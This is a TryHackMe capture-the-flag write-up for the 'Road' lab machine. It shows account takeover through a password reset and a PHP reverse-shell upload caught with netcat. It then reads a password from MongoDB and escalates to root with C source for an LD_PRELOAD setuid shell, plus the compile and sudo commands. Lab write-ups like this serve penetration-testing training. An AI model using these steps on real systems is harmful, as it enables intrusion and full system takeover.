Hello this is my first writeup in Pen testing and CTF in TryHackMe. I will get straight into the matter. let's start



## information gathering & reconnaissance




**** first thing happens in pen testing and ctf is reconnaissance. so, i used rustscan tool via this command:-
       rustscan -a 10.10.37.236


****and result is :-
       Open 10.10.37.236:22
       Open 10.10.37.236:80

       



    there are 2 ports open on this machine, open browser and write ip machine, and open this page 


![road](https://user-images.githubusercontent.com/101402676/236389845-7553fc90-0dd4-48ee-9dac-d4721dbf7ecf.png)


















* use dir tool, write 

   gobuster dir -u http://10.10.37.236 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt 


result:-
  /assets (Status: 301)
  /v2 (Status: 301)
  /server-status (Status: 403)
  /phpMyAdmin (Status: 301)




write in the URL path /V2, it opened login page, but we don't have account. i tried some of vulnerability but didn't get any. in here regist as regular user and browse profile 


after enter edit profile note that in in the last line of page let admin email. 
![road2 ](https://user-images.githubusercontent.com/101402676/236391511-44c11539-f57f-4841-b969-6a9106242974.png)





  we can use this while changeing password by intercept it with burp suite or reload page by inspect. going to reset user on the left and write 
 admin@sky.thm and change password. then logout with regular user and login as admin user 
![road 3](https://user-images.githubusercontent.com/101402676/236392591-fbf29cd9-1b89-43f3-a402-00c6125bd054.png)

admin login  user 
![road4 ](https://user-images.githubusercontent.com/101402676/236393273-71d59327-12ff-40e6-8c76-f9bcce60e062.png)




we now on another user 
![road5](https://user-images.githubusercontent.com/101402676/236393773-b86f3e60-cfaf-405f-886a-8305be67b094.png)

enter profile page in the last page we can upload shell to get our reverse shell, we can now get get reverse shell via this link https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php copy this and paste on your machne, change ip address to your ip machine and upload this script on website  




![road7](https://user-images.githubusercontent.com/101402676/236397928-e24ea8bb-dbc0-483a-9169-715234c33114.png)



do this steps:-

write on your terminal  nc -nvlp 1234 
upload your script on website 
going to this path /v2/profileimages/revshell.php



![road8](https://user-images.githubusercontent.com/101402676/236398555-4b84f6da-c2bc-4613-8199-14e35484cbf4.png)


Now we get reverse shell 


write this command  python3 -c 'import pty;pty.spawn("/bin/bash")'    which uses Python to spawn a better featured bash shell


![road9](https://user-images.githubusercontent.com/101402676/236399267-96704b20-f00f-47ac-90ef-3558232f6af4.png)

now we get better bash shell 

the first mission is get user.txt, this is in webdevoloper user 
ging to /home/webdeveloper/user.txt 

![road10](https://user-images.githubusercontent.com/101402676/236400136-5a524ef2-553d-4a53-ab09-0ae39de3ff8b.png)




now we get the first flag !!!!


we need transfer from ww-data user to webdevoloper user, open /etc/passwd  note there are 2 database created on this system 

![road11](https://user-images.githubusercontent.com/101402676/236402133-ba18d375-814a-4f0c-ba4a-f8e8e8385af3.png)




i decided to open mongodb, write in terminal mongo 
![road12](https://user-images.githubusercontent.com/101402676/236403445-0e8d8d9e-da77-4b31-9e3f-25474609a189.png)



write show dbs to list the available databases. The backup database looks the most interesting


![road13](https://user-images.githubusercontent.com/101402676/236404005-d01f7a40-5deb-4e26-83f5-439ad87885a2.png)


enter backup 

![road14](https://user-images.githubusercontent.com/101402676/236404203-c77a1678-c6de-4bf8-81f2-b2dc5602ebdd.png)


Enter show collections;to list the tables on the database. We find a table user which could be interesting

![road15](https://user-images.githubusercontent.com/101402676/236404744-76095585-beda-422d-8421-6ca3fae1c175.png)



Enter db.user.find(); to read the contents of the table. Bam! we obtain passwords for the user webdeveloper

![road16](https://user-images.githubusercontent.com/101402676/236405065-80b067f8-a35c-483b-b227-7d36366872d7.png)


now we get the password of web devoloper user, we can get with ssh 
write ssh webdevoloper@ip enter and then enter password 

![road17](https://user-images.githubusercontent.com/101402676/236405994-97904a2c-a355-41ac-a3b5-c330bd4253bd.png)



now we want to know the privilege of webdevoloper user, write sudo -l 

![road18](https://user-images.githubusercontent.com/101402676/236406304-1b92625b-359f-4003-b457-f421253c4894.png)

LDPRELOAD:-
  any program run Linux operating system need to be loading for libraries to start work, because it needs these libraries when start or run.
  Ld preload give to the program the libraries that program need it while running. 
  Ld preload vulnerability exist when give Ld preload variable malicious program and this led to be root. 
  Note that Ld preload when running it running as root user. 

Check for LD_PRELOAD (with the env_keep option)

![road19](https://user-images.githubusercontent.com/101402676/236411323-7389dffb-54d6-443d-953f-33323e28788a.png)


now we need to run script with c programming language. we need this script to spawn bash shell script (this is malicious script)
open nano with extention c and write :-

#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
 unsetenv("LD_PRELOAD");
 setgid(0);
 setuid(0);
 system("/bin/bash");
}





![road20](https://user-images.githubusercontent.com/101402676/236412041-acf3d99a-cefa-41ae-b20b-dbe3f8c0456f.png)



save the script and compile with gcc, write :-
gcc -fPIC -shared -o shell.so exploit.c -nostartfiles

![road21](https://user-images.githubusercontent.com/101402676/236412643-5d4686a9-26e6-4856-82ca-deca03c57772.png)



now we run ldpreload as root, write :-
sudo LD_PRELOAD=/tmp/shell.so sky_backup_utility

![road22](https://user-images.githubusercontent.com/101402676/236413226-f016e6a4-f8b5-44c8-af4c-749c2fe9e8c3.png)


now we are root !!!

open the root flag by write :-

cat /root/root.txt

![road23](https://user-images.githubusercontent.com/101402676/236413570-47d723f2-2f98-47ea-af74-2ea645295932.png)



now we get the two flags!!!


Thankyou......







